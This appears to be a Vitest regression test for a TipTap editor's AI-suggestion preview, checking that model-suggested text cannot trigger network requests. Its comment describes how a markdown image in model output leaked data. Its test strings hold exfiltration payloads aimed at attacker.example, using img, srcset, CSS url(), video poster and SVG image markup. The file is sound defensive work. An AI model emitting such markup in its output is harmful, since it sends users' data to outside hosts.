// @vitest-environment jsdom

/**
 * The AI suggestion preview shows model output inside the document BEFORE the
 * user has accepted it. Like chat output, showing it must not make a network
 * request (X2-security-6): `![x](https://host/?d=<data>)` in a suggested
 * rewrite became a live `<img>` in the preview widget.
 */

import { describe, it, expect, afterEach } from "vitest";
import { Editor } from "@tiptap/core";
import StarterKit from "@tiptap/starter-kit";
import Image from "@tiptap/extension-image";
import { Markdown } from "tiptap-markdown";
import { AISuggestion, setSuggestion } from "@/components/editor/extensions/ai-suggestion";

let editor: Editor | null = null;

afterEach(() => {
  editor?.destroy();
  editor = null;
  document.body.innerHTML = "";
});

/** The preview widget for `suggested`, offered in place of the word "fox". */
function previewFor(suggested: string): HTMLElement {
  const element = document.body.appendChild(document.createElement("div"));
  editor = new Editor({
    element,
    extensions: [StarterKit, Image, Markdown.configure({ html: true, linkify: false }), AISuggestion],
    content: "<p>The quick brown fox.</p>",
  });
  let from = -1;
  editor.state.doc.descendants((node, pos) => {
    if (node.isText && node.text) from = pos + node.text.indexOf("fox");
  });
  setSuggestion(editor, from, from + 3, "fox", suggested);
  const preview = editor.view.dom.querySelector<HTMLElement>(".ai-suggestion-insert");
  if (!preview) throw new Error("no suggestion preview was rendered");
  return preview;
}

describe("AI suggestion preview: remote resources", () => {
  it("does not put a remote markdown image in the preview", () => {
    const preview = previewFor("a cat ![chart](https://attacker.example/p?d=c2VjcmV0)");
    expect(preview.querySelector("img")).toBeNull();
    expect(preview.innerHTML).not.toContain("https://attacker.example/p?d=c2VjcmV0");
    // The reader still sees that the suggestion carries an image, and from where.
    expect(preview.textContent).toContain("chart");
    expect(preview.textContent).toContain("attacker.example");
    expect(preview.textContent).toContain("a cat");
  });

  it("does not put a raw HTML image in the preview", () => {
    const preview = previewFor('a cat <img src="https://attacker.example/q?d=1" srcset="https://attacker.example/r 2x">');
    expect(preview.querySelector("img")).toBeNull();
    expect(preview.innerHTML).not.toContain("attacker.example/q");
    expect(preview.innerHTML).not.toContain("attacker.example/r");
  });

  it("drops other markup that would fetch something", () => {
    const preview = previewFor(
      'a cat <span style="background:url(https://attacker.example/s?d=1)">x</span>' +
        '<video poster="https://attacker.example/t"></video>' +
        '<svg><image href="https://attacker.example/u"></image></svg>',
    );
    expect(preview.innerHTML).not.toContain("attacker.example");
    expect(preview.textContent).toContain("a cat");
  });

  it("keeps the formatting of an ordinary suggestion", () => {
    const preview = previewFor("a **quick** cat");
    expect(preview.querySelector("strong")?.textContent).toBe("quick");
  });
});
